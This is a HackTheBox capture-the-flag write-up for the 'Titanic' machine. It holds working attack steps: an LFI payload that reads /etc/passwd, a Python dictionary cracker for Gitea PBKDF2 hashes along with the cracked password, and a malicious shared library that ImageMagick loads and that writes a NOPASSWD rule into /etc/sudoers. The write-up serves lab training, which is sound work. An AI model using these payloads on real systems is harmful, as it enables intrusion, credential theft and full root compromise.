---
title: "Titanic HackTheBox Writeup: LFI, Gitea and ImageMagick Exploitation"
description: >-
  Titanic HackTheBox Easy Linux machine writeup covering Local File Inclusion
  (LFI), Gitea Database Extraction, ImageMagick Exploit (Privilege Escalation),
  with practical enumeration, exploitation, foot
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - titanic
  - local-file-inclusion-lfi
  - gitea-database-extraction
  - imagemagick-exploit-privilege-escalation
  - penetration-testing
  - privilege-escalation
---

# Titanic

{% embed url="http://app.hackthebox.com/machines/648" %}

{% hint style="warning" %}
**Skills:**

* **Local File Inclusion (LFI)**
* **Gitea Database Extraction**
* **ImageMagick Exploit (Privilege Escalation)**
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (561).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (562).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.55 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (563).png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard (22.80)

```bash
nmap -sCV -p22,80 10.10.11.55 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (564).png" alt=""><figcaption></figcaption></figure>

We then add the IP to our `/etc/hosts` file:

<figure><img src="../../../.gitbook/assets/image (565).png" alt="" width="563"><figcaption></figcaption></figure>

### Scanning port 80 (HTTP)

####

<figure><img src="../../../.gitbook/assets/image (566).png" alt=""><figcaption></figcaption></figure>

### Scanning port 80 (HTTP)

#### Technology detection

With `wappalyzer`, we identify that the site uses **Flask and Python**

<figure><img src="../../../.gitbook/assets/image (568).png" alt="" width="349"><figcaption></figcaption></figure>

## Local File Inclusion (LFI) <a href="#fb9e" id="fb9e"></a>

<figure><img src="../../../.gitbook/assets/image (569).png" alt="" width="423"><figcaption></figcaption></figure>

The site offers an option to order a trip, which returns a JSON file.

<figure><img src="../../../.gitbook/assets/image (570).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (571).png" alt="" width="563"><figcaption></figcaption></figure>

By intercepting the request with **Burp Suite**, we notice a `download` parameter which allows access to the files:

<figure><img src="../../../.gitbook/assets/image (572).png" alt=""><figcaption></figcaption></figure>

```bash
/download?ticket=9bff28d2-2f3a-4e5d-8879-576eb1dadf8b.json
```

We test a file inclusion:

```
/download?ticket=/etc/passwd
```

<figure><img src="../../../.gitbook/assets/image (573).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (574).png" alt=""><figcaption></figcaption></figure>

With `curl`:

```
curl -s --path-as-is http://titanic.htb/download?ticket=/etc/passwd
```

We retrieve the system users, including **developer**.

<figure><img src="../../../.gitbook/assets/image (575).png" alt=""><figcaption></figcaption></figure>

### Subdomain Fuzzing

We search for subdomains with **Gobuster**:

```bash
gobuster vhost -u http://titanic.htb/ --append-domain -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 100 -r
```

<figure><img src="../../../.gitbook/assets/image (576).png" alt=""><figcaption></figcaption></figure>

We discover **dev.titanic.htb**, which we add to `/etc/hosts`.

<figure><img src="../../../.gitbook/assets/image (577).png" alt="" width="563"><figcaption></figcaption></figure>

## Gitea Exploitation

On the **dev** subdomain, we find a **Gitea** instance.

<figure><img src="../../../.gitbook/assets/image (578).png" alt=""><figcaption></figcaption></figure>

#### Creating a user

<figure><img src="../../../.gitbook/assets/image (579).png" alt=""><figcaption></figcaption></figure>

We find a password stored in plain text (database):

<figure><img src="../../../.gitbook/assets/image (582).png" alt=""><figcaption></figcaption></figure>

While exploring the Gitea SQLite database, we find its path:

<figure><img src="../../../.gitbook/assets/image (583).png" alt=""><figcaption></figcaption></figure>

`/home/developer/gitea/data/gitea/gitea.db`

<figure><img src="../../../.gitbook/assets/image (584).png" alt=""><figcaption></figcaption></figure>

On s'y connecte :

```sql
sqlite3 gitea.db
.tables
```

<figure><img src="../../../.gitbook/assets/image (585).png" alt=""><figcaption></figcaption></figure>

Then extract the password hashes:

```sql
SELECT lower_name, passwd, salt FROM user;
```

<figure><img src="../../../.gitbook/assets/image (586).png" alt=""><figcaption></figcaption></figure>

### Salted Hash Brute Force

#### Hash:

```
e531d398946137baea70ed6a680a54385ecff131309c0bd8f225f284406b7cbc8efc5dbef30bf1682619263444ea594cfb56|8bf3e3452b78544f8bee9400d6936d34
```

#### Salt:

```
b8dc26d526439f6f2f4523fa8ea522a2
```

We use a Python script to break the hash:

```python
import hashlib
import binascii
 
def pbkdf2_hash(password, salt, iterations=50000, dklen=50):
    hash_value = hashlib.pbkdf2_hmac(
        'sha256',
        password.encode('utf-8'),
        salt,
        iterations,
        dklen
    )
    return hash_value
 
def find_matching_password(dictionary_file, target_hash, salt, iterations=50000, dklen=50):
    target_hash_bytes = binascii.unhexlify(target_hash)
    
    with open(dictionary_file, 'r', encoding='utf-8') as file:
        count = 0
        for line in file:
            password = line.strip()
            hash_value = pbkdf2_hash(password, salt, iterations, dklen)
            count += 1
            print(f"Count: {count}: {password}")
            if hash_value == target_hash_bytes:
                print(f"/nFound password: {password}")
                return password
        print("Password not found.")
        return None
 
salt = binascii.unhexlify('8bf3e3452b78544f8bee9400d6936d34')
target_hash = 'e531d398946137baea70ed6a680a54385ecff131309c0bd8f225f284406b7cbc8efc5dbef30bf1682619263444ea594cfb56'
dictionary_file = '/usr/share/wordlists/rockyou.txt'
find_matching_password(dictionary_file, target_hash, salt)
```

#### - The password found is **25282528**.

<figure><img src="../../../.gitbook/assets/image (590).png" alt=""><figcaption></figcaption></figure>

On se connecte en SSH :

```bash
ssh developer@ticanic.htb
```

<figure><img src="../../../.gitbook/assets/image (588).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (589).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation

### Cron Job - Exploitation d'ImageMagick

In `/opt/`, we find a script `script.sh` executed automatically

<figure><img src="../../../.gitbook/assets/image (591).png" alt=""><figcaption></figcaption></figure>

```bash
cd /opt/app/static/assets/images
truncate -s 0 metadata.log
find /opt/app/static/assets/images/ -type f -name "*.jpg" | xargs /usr/bin/magick identify >> metadata.log
```

> This shell script first moves to the `/opt/app/static/assets/images` folder, then it dumps the `metadata.log` file if it exists. Then it searches for all `.jpg` files in that directory and uses ImageMagick's `identify` command to extract their metadata (size, format, color depth, etc.). This information is then saved in `metadata.log`. Thus, this script allows you to generate an updated metadata file for all JPG images present in the specified folder.

The script uses **ImageMagick**, a vulnerable version.

```bash
magicks --version
```

<figure><img src="../../../.gitbook/assets/image (592).png" alt=""><figcaption></figcaption></figure>

### Exploitation via `LD_PRELOAD`

We create a `a.c` file:

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("echo 'developer ALL=(ALL) NOPASSWD:ALL' | sudo tee -a /etc/sudoers");
}
```

Compilation :

```bash
gcc -fPIC -shared -o ./libxcb.so.1 a.c -nostartfiles
```

<figure><img src="../../../.gitbook/assets/image (597).png" alt=""><figcaption></figcaption></figure>

We add it to the directory monitored and executable by `ImageMagick`. Then, we execute:

```bash
su root
```

<figure><img src="../../../.gitbook/assets/image (598).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (596).png" alt="" width="518"><figcaption></figcaption></figure>
